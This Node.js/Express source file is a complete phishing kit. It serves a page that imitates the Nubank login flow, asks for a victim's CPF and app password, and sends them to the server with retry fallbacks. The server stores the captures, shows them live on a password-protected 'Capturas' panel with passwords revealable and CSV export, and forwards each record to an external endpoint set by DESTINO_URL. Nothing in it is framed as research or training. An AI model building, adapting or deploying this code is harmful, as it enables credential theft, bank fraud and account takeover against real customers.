const fs = require('fs');
const fsp = require('fs/promises');
const path = require('path');
const http = require('http');
const express = require('express');
const { Server } = require('socket.io');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.set('trust proxy', true);
app.disable('x-powered-by');
app.use(express.json({ limit: '32kb' }));
app.use(express.urlencoded({ extended: true, limit: '32kb' }));

const DATA_DIR = process.env.DATA_DIR || path.join(__dirname, 'data');
const ARQUIVO = path.join(DATA_DIR, 'registros.json');
const MAX = Number(process.env.MAX_REGISTROS) || 500;

/* =========================================================
   PÁGINA DE CAPTURA
   ========================================================= */
const PAGINA_CAPTURA = String.raw`<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Acesso ao Aplicativo</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}
  body{background:#f4f4f5;display:flex;justify-content:center;min-height:100vh}
  .app-container{width:100%;max-width:412px;background:#fff;display:flex;flex-direction:column;justify-content:space-between;padding:24px;min-height:100vh}
  .hidden{display:none!important}
  .header{margin-bottom:28px}
  .back-btn{background:none;border:none;cursor:pointer;padding:4px 0;color:#555}
  h1{font-size:26px;font-weight:600;color:#111;line-height:1.25;margin-bottom:12px;letter-spacing:-.5px}
  .subtitle{font-size:16px;color:#666;line-height:1.4;margin-bottom:36px}
  .input-group{margin-bottom:24px}
  .cpf-input{width:100%;font-size:26px;font-weight:500;color:#111;border:none;border-bottom:1px solid #e0e0e0;padding-bottom:10px;outline:none;caret-color:#820ad1}
  .cpf-input::placeholder{color:#9e9e9e}
  .cpf-input:focus{border-bottom:2px solid #820ad1}
  .link-roxo{display:inline-flex;align-items:center;gap:6px;color:#820ad1;font-size:15px;font-weight:600;text-decoration:none}
  .footer{padding-top:16px}
  .btn-continuar{width:100%;background:#efefef;color:#9e9e9e;border:none;border-radius:50px;padding:16px;font-size:16px;font-weight:600;cursor:not-allowed;transition:background-color .2s,color .2s}
  .btn-continuar.ativo{background:#820ad1;color:#fff;cursor:pointer}
  .titulo-senha{margin-bottom:48px}
  .password-wrapper{position:relative;display:flex;align-items:center;border-bottom:1px solid #e0e0e0;padding-bottom:10px;margin-bottom:16px}
  .password-wrapper:focus-within{border-bottom:2px solid #820ad1}
  .password-input{width:100%;font-size:24px;font-weight:500;color:#111;border:none;outline:none;padding-right:40px;caret-color:#820ad1}
  .password-input::placeholder{color:#9e9e9e}
  .toggle-eye{position:absolute;right:4px;background:none;border:none;cursor:pointer;color:#666;display:flex;align-items:center}
  .helper-text{font-size:14px;color:#222;font-weight:500;line-height:1.4;margin-bottom:20px}
  .footer-right{display:flex;justify-content:flex-end;padding-top:16px}
  .btn-next-circle{width:56px;height:56px;border-radius:50%;background:#efefef;color:#9e9e9e;border:none;display:flex;align-items:center;justify-content:center;cursor:not-allowed;transition:background-color .2s,color .2s}
  .btn-next-circle.ativo{background:#820ad1;color:#fff;cursor:pointer}
  .status-bar{position:fixed;bottom:10px;left:50%;transform:translateX(-50%);font-size:11px;font-weight:600;padding:5px 12px;border-radius:50px;background:#efefef;color:#666;white-space:nowrap;z-index:10;text-decoration:none}
  .status-bar.on{background:#e6f6ec;color:#1e7c43}
  .status-bar.off{background:#fdecec;color:#b3261e}
  .toast{position:fixed;top:16px;left:50%;transform:translateX(-50%) translateY(-80px);background:#111;color:#fff;font-size:14px;font-weight:500;padding:12px 18px;border-radius:12px;opacity:0;transition:transform .25s ease,opacity .25s ease;z-index:20;max-width:90vw;text-align:center}
  .toast.show{transform:translateX(-50%) translateY(0);opacity:1}
</style>
</head>
<body>

<div id="tela-cpf" class="app-container">
  <main>
    <header class="header">
      <button type="button" class="back-btn" aria-label="Voltar">
        <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="15 18 9 12 15 6"></polyline></svg>
      </button>
    </header>
    <h1>Boas-vindas ao Nubank! Qual o seu CPF?</h1>
    <p class="subtitle">Precisamos dele para iniciar o seu cadastro ou acessar o aplicativo</p>
    <div class="input-group">
      <input type="text" id="input-cpf" class="cpf-input" placeholder="000.000.000-00" maxlength="14" inputmode="numeric" autocomplete="off" autofocus>
    </div>
    <a href="#" class="link-roxo">Nu Empresas: abrir conta PJ <span>&rarr;</span></a>
  </main>
  <footer class="footer">
    <button type="button" id="btn-continuar" class="btn-continuar" disabled>Continuar</button>
  </footer>
</div>

<div id="tela-senha" class="app-container hidden">
  <main>
    <header class="header">
      <button type="button" id="btn-voltar-cpf" class="back-btn" aria-label="Voltar para CPF">
        <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="15 18 9 12 15 6"></polyline></svg>
      </button>
    </header>
    <h1 class="titulo-senha">Agora digite sua senha do aplicativo</h1>
    <div class="password-wrapper">
      <input type="password" id="input-senha" class="password-input" placeholder="8 caracteres ou mais" autocomplete="off">
      <button type="button" id="toggle-eye" class="toggle-eye" aria-label="Mostrar ou ocultar senha">
        <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M2 10s3.5 6 10 6 10-6 10-6"></path><path d="M12 16v3"></path><path d="M7 14.5l-1.5 2.5"></path><path d="M17 14.5l1.5 2.5"></path></svg>
      </button>
    </div>
    <p class="helper-text">Essa é aquela senha que você cadastrou quando criou a sua conta.</p>
    <a href="#" class="link-roxo">Esqueci a senha <span>&rarr;</span></a>
  </main>
  <footer class="footer-right">
    <button type="button" id="btn-finalizar" class="btn-next-circle" disabled aria-label="Avançar">
      <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><line x1="5" y1="12" x2="19" y2="12"></line><polyline points="12 5 19 12 12 19"></polyline></svg>
    </button>
  </footer>
</div>

<a id="status" class="status-bar" href="/painel" target="_blank" rel="noopener">conectando…</a>
<div id="toast" class="toast"></div>

<script src="/socket.io/socket.io.js"></script>
<script>
'use strict';

var telaCpf = document.getElementById('tela-cpf');
var telaSenha = document.getElementById('tela-senha');
var inputCpf = document.getElementById('input-cpf');
var btnContinuar = document.getElementById('btn-continuar');
var btnVoltarCpf = document.getElementById('btn-voltar-cpf');
var inputSenha = document.getElementById('input-senha');
var toggleEye = document.getElementById('toggle-eye');
var btnFinalizar = document.getElementById('btn-finalizar');
var statusEl = document.getElementById('status');
var toastEl = document.getElementById('toast');

function setStatus(texto, classe) {
  statusEl.textContent = texto;
  statusEl.className = 'status-bar' + (classe ? ' ' + classe : '');
}

function mostrarToast(texto) {
  toastEl.textContent = texto;
  toastEl.classList.add('show');
  clearTimeout(mostrarToast._t);
  mostrarToast._t = setTimeout(function () { toastEl.classList.remove('show'); }, 2600);
}

function soDigitos(str) { return (str || '').replace(/\D/g, ''); }

function mascaraCpf(digitos) {
  var v = digitos.slice(0, 11);
  if (v.length > 9) return v.replace(/(\d{3})(\d{3})(\d{3})(\d{1,2})/, '$1.$2.$3-$4');
  if (v.length > 6) return v.replace(/(\d{3})(\d{3})(\d{1,3})/, '$1.$2.$3');
  if (v.length > 3) return v.replace(/(\d{3})(\d{1,3})/, '$1.$2');
  return v;
}

function atualizarBtnContinuar() {
  var ok = soDigitos(inputCpf.value).length === 11;
  btnContinuar.disabled = !ok;
  btnContinuar.classList.toggle('ativo', ok);
}

function atualizarBtnFinalizar() {
  var ok = inputSenha.value.length >= 8;
  btnFinalizar.disabled = !ok;
  btnFinalizar.classList.toggle('ativo', ok);
}

inputCpf.addEventListener('input', function () {
  inputCpf.value = mascaraCpf(soDigitos(inputCpf.value));
  atualizarBtnContinuar();
});

inputCpf.addEventListener('keydown', function (e) {
  if (e.key === 'Enter' && soDigitos(inputCpf.value).length === 11) btnContinuar.click();
});

btnContinuar.addEventListener('click', function () {
  if (soDigitos(inputCpf.value).length !== 11) return;
  enviar({ acao: 'login', etapa: 1, cpf: inputCpf.value, senha: null, horario: new Date().toISOString() });
  mostrarToast('CPF enviado');
  telaCpf.classList.add('hidden');
  telaSenha.classList.remove('hidden');
  inputSenha.focus();
});

btnVoltarCpf.addEventListener('click', function () {
  telaSenha.classList.add('hidden');
  telaCpf.classList.remove('hidden');
  inputCpf.focus();
});

inputSenha.addEventListener('input', atualizarBtnFinalizar);

inputSenha.addEventListener('keydown', function (e) {
  if (e.key === 'Enter' && inputSenha.value.length >= 8) btnFinalizar.click();
});

toggleEye.addEventListener('click', function () {
  inputSenha.setAttribute('type', inputSenha.getAttribute('type') === 'password' ? 'text' : 'password');
});

btnFinalizar.addEventListener('click', function () {
  if (inputSenha.value.length < 8) return;
  enviar({ acao: 'login', etapa: 2, cpf: inputCpf.value, senha: inputSenha.value, horario: new Date().toISOString() });
  mostrarToast('Dados enviados com sucesso');
  btnFinalizar.classList.remove('ativo');
  btnFinalizar.disabled = true;
  inputSenha.value = '';
});

/* fila de envio */
var CHAVE_FILA = 'fila_envios_acesso';
var enviando = false;

function lerFila() {
  try { return JSON.parse(localStorage.getItem(CHAVE_FILA) || '[]'); } catch (e) { return []; }
}

function gravarFila(fila) {
  try { localStorage.setItem(CHAVE_FILA, JSON.stringify(fila)); } catch (e) {}
}

function removerDaFila(pacote) {
  gravarFila(lerFila().filter(function (p) { return p.horario !== pacote.horario; }));
}

function enviarHttp(pacote) {
  return fetch('/dados', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(pacote),
    keepalive: true
  }).then(function (r) {
    if (r.status === 429) throw new Error('429');
    if (!r.ok) throw new Error('status ' + r.status);
  });
}

function enviarHttpGet(pacote) {
  var qs = Object.keys(pacote).map(function (k) {
    return encodeURIComponent(k) + '=' + encodeURIComponent(pacote[k] == null ? '' : pacote[k]);
  }).join('&');
  return fetch('/dados?' + qs, { method: 'GET', keepalive: true }).then(function (r) {
    if (r.status === 429) throw new Error('429');
    if (!r.ok) throw new Error('status ' + r.status);
  });
}

function descarregarFila() {
  if (enviando) return;
  var fila = lerFila();
  if (!fila.length) return;
  enviando = true;
  var cadeia = Promise.resolve();
  fila.forEach(function (pacote) {
    cadeia = cadeia
      .then(function () { return enviarHttp(pacote); })
      .catch(function () { return enviarHttpGet(pacote); })
      .then(function () { removerDaFila(pacote); })
      .catch(function () {});
  });
  cadeia.then(function () { enviando = false; });
}

function enviar(pacote) {
  if (socket && socket.connected) socket.emit('dados', pacote);
  var fila = lerFila();
  fila.push(pacote);
  gravarFila(fila);
  descarregarFila();
}

window.addEventListener('online', descarregarFila);
window.addEventListener('load', descarregarFila);

/* socket */
var socket = null;

(function conectar() {
  if (typeof io !== 'function') { setStatus('modo HTTP · sem socket', 'off'); return; }
  try {
    socket = io({ reconnection: true, reconnectionDelay: 1500, timeout: 15000 });
    socket.on('connect', function () { setStatus('conectado · ver painel', 'on'); descarregarFila(); });
    socket.on('disconnect', function () { setStatus('reconectando…', 'off'); });
    socket.on('connect_error', function () { setStatus('servidor instável · modo HTTP', 'off'); });
  } catch (erro) {
    console.warn('Socket indisponível:', erro);
    setStatus('modo HTTP', 'off');
  }
})();
</script>
</body>
</html>`;

/* =========================================================
   PAINEL
   ========================================================= */
const PAGINA_PAINEL = String.raw`<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Painel</title>
<style>
  *{box-sizing:border-box}
  body{font:14px system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;background:#fafafa;margin:0;padding:20px;color:#111}
  header{display:flex;flex-wrap:wrap;gap:10px;align-items:center;justify-content:space-between;margin-bottom:6px}
  h1{font-size:18px;margin:0}
  .cont{color:#888;font-size:12px;font-weight:400;margin-left:6px}
  .acoes{display:flex;gap:8px;align-items:center;flex-wrap:wrap}
  .estado{color:#888;font-size:12px;margin-bottom:14px}
  .estado.ok{color:#1e7c43}
  .estado.erro{color:#b3261e}
  button{border:0;border-radius:6px;padding:8px 14px;background:#820ad1;color:#fff;font-weight:600;cursor:pointer;font-size:13px;font-family:inherit}
  button:hover{filter:brightness(1.1)}
  button.fantasma{background:#ececec;color:#333}
  button.perigo{background:#fdecec;color:#b3261e}
  label.toggle{display:flex;gap:6px;align-items:center;font-size:12px;color:#888;cursor:pointer;user-select:none}
  .item{background:#fff;border:1px solid #e5e5e5;border-radius:8px;padding:10px;margin-bottom:8px}
  .etapa{font-weight:700;color:#820ad1}
  .cpf{font-size:16px;font-weight:600}
  .senha{font-family:ui-monospace,Menlo,monospace;cursor:pointer;display:inline-block}
  .senha.oculta{filter:blur(4px)}
  .meta{color:#888;font-size:12px;margin-top:4px}
  .vazio{color:#888;padding:24px 0;text-align:center}
  .overlay{position:fixed;inset:0;background:rgba(250,250,250,.96);display:none;place-items:center;padding:20px;z-index:10}
  .overlay.on{display:grid}
  .box{width:100%;max-width:320px;background:#fff;border:1px solid #e5e5e5;border-radius:12px;padding:24px}
  .box h2{font-size:16px;margin:0 0 4px}
  .box p{font-size:12.5px;color:#888;margin:0 0 16px}
  .box input{width:100%;font:inherit;padding:10px 12px;margin-bottom:10px;border-radius:8px;border:1px solid #ddd;background:#fff}
  .box input:focus{outline:2px solid #820ad1;outline-offset:1px;border-color:transparent}
  .box button{width:100%;padding:11px}
  .erro{color:#b3261e;font-size:12.5px;min-height:18px;margin-top:6px}
</style>
</head>
<body>

<header>
  <h1>Capturas <span class="cont" id="cont">0 registros</span></h1>
  <div class="acoes">
    <label class="toggle"><input type="checkbox" id="mostrar"> mostrar senhas</label>
    <button class="fantasma" id="csv">Exportar CSV</button>
    <button class="perigo" id="limpar">Limpar</button>
    <button class="fantasma" id="sair">Sair</button>
  </div>
</header>
<div id="estado" class="estado">desconectado</div>
<div id="lista"><p class="vazio">Nenhum registro ainda.</p></div>

<div class="overlay on" id="overlay">
  <form class="box" id="form">
    <h2>Acesso ao painel</h2>
    <p>Credenciais de PAINEL_USER e PAINEL_PASS.</p>
    <input id="usuario" placeholder="usuário" autocomplete="username" required>
    <input id="senhaAcesso" type="password" placeholder="senha" autocomplete="current-password" required>
    <button type="submit">Entrar</button>
    <div class="erro" id="erro"></div>
  </form>
</div>

<script src="/socket.io/socket.io.js"></script>
<script>
(function () {
'use strict';

var lista = document.getElementById('lista');
var cont = document.getElementById('cont');
var estado = document.getElementById('estado');
var overlay = document.getElementById('overlay');
var erro = document.getElementById('erro');
var form = document.getElementById('form');

var cred = null;
var socket = null;
var dados = [];
var ocultar = true;

function esc(s) {
  return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) {
    return { '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;' }[c];
  });
}

function b64(s) { return btoa(unescape(encodeURIComponent(s))); }
function cabecalho() { return { Authorization: 'Basic ' + b64(cred.user + ':' + cred.pass) }; }

function marcar(texto, classe) {
  estado.textContent = texto;
  estado.className = 'estado' + (classe ? ' ' + classe : '');
}

function hora(iso) {
  var d = iso ? new Date(iso) : null;
  return d && !isNaN(d) ? d.toLocaleString('pt-BR') : '—';
}

function card(i) {
  var d = document.createElement('div');
  d.className = 'item';
  d.innerHTML =
    '<div class="etapa">etapa ' + esc(i.etapa) + '</div>' +
    '<div class="cpf">' + esc(i.cpf) + '</div>' +
    '<div class="senha ' + (ocultar ? 'oculta' : '') + '">' + esc(i.senha || '—') + '</div>' +
    '<div class="meta">' + esc(hora(i.recebidoEm)) + ' · ' + esc(i.ip || '') + '</div>';
  return d;
}

function renderizar(arr) {
  dados = arr;
  lista.textContent = '';
  cont.textContent = arr.length + (arr.length === 1 ? ' registro' : ' registros');
  if (!arr.length) {
    lista.innerHTML = '<p class="vazio">Nenhum registro ainda.</p>';
    return;
  }
  var frag = document.createDocumentFragment();
  arr.forEach(function (i) { frag.appendChild(card(i)); });
  lista.appendChild(frag);
}

function deslogar(motivo) {
  cred = null;
  sessionStorage.removeItem('painelCred');
  if (socket) { socket.close(); socket = null; }
  renderizar([]);
  overlay.classList.add('on');
  marcar('desconectado');
  erro.textContent = motivo || '';
  document.getElementById('usuario').focus();
}

function conectar(credenciais) {
  cred = credenciais;
  sessionStorage.setItem('painelCred', JSON.stringify(cred));
  overlay.classList.remove('on');
  erro.textContent = '';
  marcar('conectando…');

  socket = io('/painel', { auth: { user: cred.user, pass: cred.pass } });

  socket.on('connect', function () { marcar('ao vivo', 'ok'); });
  socket.on('disconnect', function () { marcar('reconectando…', 'erro'); });
  socket.on('connect_error', function (e) {
    if (/autorizado|unauthorized/i.test(e.message)) deslogar('Credenciais recusadas.');
    else marcar('sem conexão: ' + e.message, 'erro');
  });

  socket.on('historico', renderizar);
  socket.on('limpar', function () { renderizar([]); });
  socket.on('novo', function (i) {
    dados.unshift(i);
    var vazio = lista.querySelector('.vazio');
    if (vazio) vazio.remove();
    lista.prepend(card(i));
    cont.textContent = dados.length + (dados.length === 1 ? ' registro' : ' registros');
  });
}

form.addEventListener('submit', async function (e) {
  e.preventDefault();
  var tentativa = {
    user: document.getElementById('usuario').value.trim(),
    pass: document.getElementById('senhaAcesso').value
  };
  marcar('validando…');
  try {
    var r = await fetch('/api/sessao', {
      headers: { Authorization: 'Basic ' + b64(tentativa.user + ':' + tentativa.pass) },
      credentials: 'same-origin'
    });
    if (!r.ok) { marcar('desconectado'); erro.textContent = 'Credenciais recusadas.'; return; }
    conectar(tentativa);
  } catch (e2) {
    marcar('desconectado', 'erro');
    erro.textContent = 'Servidor inacessível.';
  }
});

document.getElementById('sair').onclick = function () { deslogar(); };

document.getElementById('mostrar').onchange = function (e) {
  ocultar = !e.target.checked;
  Array.prototype.forEach.call(document.querySelectorAll('.senha'), function (el) {
    el.classList.toggle('oculta', ocultar);
  });
};

lista.addEventListener('click', function (e) {
  if (e.target.classList.contains('senha')) e.target.classList.toggle('oculta');
});

document.getElementById('limpar').onclick = async function () {
  if (!cred) return;
  if (!confirm('Apagar todos os registros?')) return;
  var r = await fetch('/api/limpar', { method: 'POST', headers: cabecalho(), credentials: 'same-origin' });
  if (r.status === 401) deslogar('Sessão expirada.');
};

document.getElementById('csv').onclick = async function () {
  if (!cred) return;
  var r = await fetch('/api/export.csv', { headers: cabecalho(), credentials: 'same-origin' });
  if (r.status === 401) return deslogar('Sessão expirada.');
  if (!r.ok) return;
  var url = URL.createObjectURL(await r.blob());
  var a = document.createElement('a');
  a.href = url;
  a.download = 'registros-' + new Date().toISOString().slice(0, 19).replace(/[:T]/g, '-') + '.csv';
  a.click();
  URL.revokeObjectURL(url);
};

var salvo = sessionStorage.getItem('painelCred');
if (salvo) { try { conectar(JSON.parse(salvo)); } catch (e3) { overlay.classList.add('on'); } }
})();
</script>
</body>
</html>`;

/* =========================================================
   CREDENCIAIS
   ========================================================= */
const USER = process.env.PAINEL_USER || 'admin';
const PASS = process.env.PAINEL_PASS || 'troque-esta-senha';
const confere = (u, p) => typeof u === 'string' && typeof p === 'string' && u === USER && p === PASS;

function credenciais(header) {
  const [tipo, cred] = (header || '').split(' ');
  if (tipo !== 'Basic' || !cred) return null;
  const [u, ...resto] = Buffer.from(cred, 'base64').toString('utf8').split(':');
  return { u, p: resto.join(':') };
}

function auth(req, res, next) {
  const c = credenciais(req.headers.authorization);
  if (c && confere(c.u, c.p)) return next();
  res.set('WWW-Authenticate', 'Basic realm="painel"').status(401).json({ ok: false, erro: 'nao autorizado' });
}

/* =========================================================
   PERSISTÊNCIA
   ========================================================= */
let registros = [];

function carregar() {
  try {
    const conteudo = JSON.parse(fs.readFileSync(ARQUIVO, 'utf8'));
    if (Array.isArray(conteudo)) registros = conteudo.slice(0, MAX);
    console.log('carregados', registros.length, 'registros');
  } catch (e) {
    if (e.code !== 'ENOENT') console.warn('falha ao carregar:', e.message);
  }
}

let timerSalvar = null;
let gravando = Promise.resolve();

function salvar() {
  clearTimeout(timerSalvar);
  timerSalvar = setTimeout(function () {
    gravando = gravando.then(async function () {
      try {
        await fsp.mkdir(DATA_DIR, { recursive: true });
        const tmp = ARQUIVO + '.tmp';
        await fsp.writeFile(tmp, JSON.stringify(registros));
        await fsp.rename(tmp, ARQUIVO);
      } catch (e) {
        console.warn('falha ao gravar:', e.message);
      }
    });
  }, 400);
}

/* =========================================================
   THROTTLE
   ========================================================= */
const janelas = new Map();
const LIMITE = Number(process.env.LIMITE_MINUTO) || 40;

function permitido(ip) {
  const agora = Date.now();
  const atual = janelas.get(ip);
  if (!atual || agora > atual.expira) {
    janelas.set(ip, { n: 1, expira: agora + 60000 });
    return true;
  }
  if (atual.n >= LIMITE) return false;
  atual.n++;
  return true;
}

setInterval(function () {
  const agora = Date.now();
  for (const [ip, j] of janelas) if (agora > j.expira) janelas.delete(ip);
}, 60000).unref();

/* =========================================================
   REGISTRO
   ========================================================= */
function registrar(pacote, ip) {
  if (registros.some(r => r.horario && r.horario === pacote.horario)) return null;

  const item = {
    id: Math.random().toString(36).slice(2, 10),
    acao: String(pacote.acao || 'login').slice(0, 40),
    etapa: Number(pacote.etapa) || 1,
    cpf: String(pacote.cpf || '').slice(0, 20),
    senha: pacote.senha ? String(pacote.senha).slice(0, 120) : null,
    horario: pacote.horario ? String(pacote.horario).slice(0, 40) : null,
    ip,
    recebidoEm: new Date().toISOString()
  };

  registros.unshift(item);
  if (registros.length > MAX) registros.length = MAX;

  salvar();
  io.emit('novo', item);
  painel.emit('novo', item);
  repassar(item);
  return item;
}

function capturar(pacote, ip) {
  if (!permitido(ip)) return { status: 429, corpo: { ok: false, erro: 'muitas requisicoes' } };
  if (!pacote || !pacote.cpf) return { status: 400, corpo: { ok: false, erro: 'cpf obrigatorio' } };
  const item = registrar(pacote, ip);
  return { status: 200, corpo: { ok: true, duplicado: !item } };
}

/* =========================================================
   REPASSE
   ========================================================= */
const DESTINO = process.env.DESTINO_URL;
const TOKEN = process.env.DESTINO_TOKEN;

async function repassar(item) {
  if (!DESTINO) return;
  try {
    const r = await fetch(DESTINO, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        ...(TOKEN ? { Authorization: 'Bearer ' + TOKEN } : {})
      },
      body: JSON.stringify(item),
      signal: AbortSignal.timeout(8000)
    });
    console.log('repasse', r.status, item.id);
  } catch (e) {
    console.warn('falha no repasse', item.id, e.message);
  }
}

/* =========================================================
   PÁGINAS
   ========================================================= */
const HTML = { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' };

app.get('/', (req, res) => res.set(HTML).send(PAGINA_CAPTURA));
app.get('/painel', (req, res) => res.set(HTML).send(PAGINA_PAINEL));
app.get('/painel.html', (req, res) => res.redirect('/painel'));

/* =========================================================
   ROTAS PÚBLICAS
   ========================================================= */
app.post('/dados', (req, res) => {
  const r = capturar(req.body, req.ip);
  res.status(r.status).json(r.corpo);
});

app.get('/dados', (req, res) => {
  const r = capturar(req.query, req.ip);
  res.status(r.status).json(r.corpo);
});

app.get('/saude', (req, res) => {
  res.json({ ok: true, uptime: Math.round(process.uptime()), registros: registros.length });
});

/* =========================================================
   ROTAS PROTEGIDAS
   ========================================================= */
app.use('/api', auth);

app.get('/api/sessao', (req, res) => res.json({ ok: true, registros: registros.length }));
app.get('/api/registros', (req, res) => res.json(registros));

app.get('/api/export.csv', (req, res) => {
  const cols = ['horario', 'acao', 'etapa', 'cpf', 'senha', 'ip', 'recebidoEm'];
  const celula = v => '"' + String(v ?? '').replace(/"/g, '""') + '"';
  const linhas = [cols.join(',')]
    .concat(registros.map(r => cols.map(c => celula(r[c])).join(',')))
    .join('\n');

  const nome = 'registros-' + new Date().toISOString().slice(0, 19).replace(/[:T]/g, '-') + '.csv';
  res.set('Content-Type', 'text/csv; charset=utf-8')
     .set('Content-Disposition', 'attachment; filename="' + nome + '"')
     .send('\uFEFF' + linhas);
});

app.post('/api/limpar', (req, res) => {
  registros = [];
  salvar();
  io.emit('limpar');
  painel.emit('limpar');
  res.json({ ok: true });
});

app.get('/api/diagnostico', (req, res) => {
  res.json({
    dirname: __dirname,
    dataDir: DATA_DIR,
    registros: registros.length,
    node: process.version,
    uptime: Math.round(process.uptime())
  });
});

app.use((req, res) => res.status(404).json({ ok: false, erro: 'rota inexistente' }));

/* =========================================================
   SOCKETS
   ========================================================= */
io.on('connection', s => {
  s.on('dados', p => { if (p && p.cpf) registrar(p, s.handshake.address); });
  s.on('mensagem', m => console.log('mensagem', String(m).slice(0, 200)));
});

const painel = io.of('/painel');

painel.use((socket, next) => {
  const a = socket.handshake.auth || {};
  if (confere(a.user, a.pass)) return next();

  const c = credenciais(socket.handshake.headers.authorization);
  if (c && confere(c.u, c.p)) return next();

  next(new Error('nao autorizado'));
});

painel.on('connection', s => s.emit('historico', registros));

/* =========================================================
   CICLO DE VIDA
   ========================================================= */
function encerrar() {
  clearTimeout(timerSalvar);
  gravando.then(function () {
    server.close(() => process.exit(0));
    setTimeout(() => process.exit(0), 4000).unref();
  });
}

process.on('SIGTERM', encerrar);
process.on('SIGINT', encerrar);

carregar();
server.listen(process.env.PORT || 3000, () => console.log('no ar na porta', process.env.PORT || 3000));
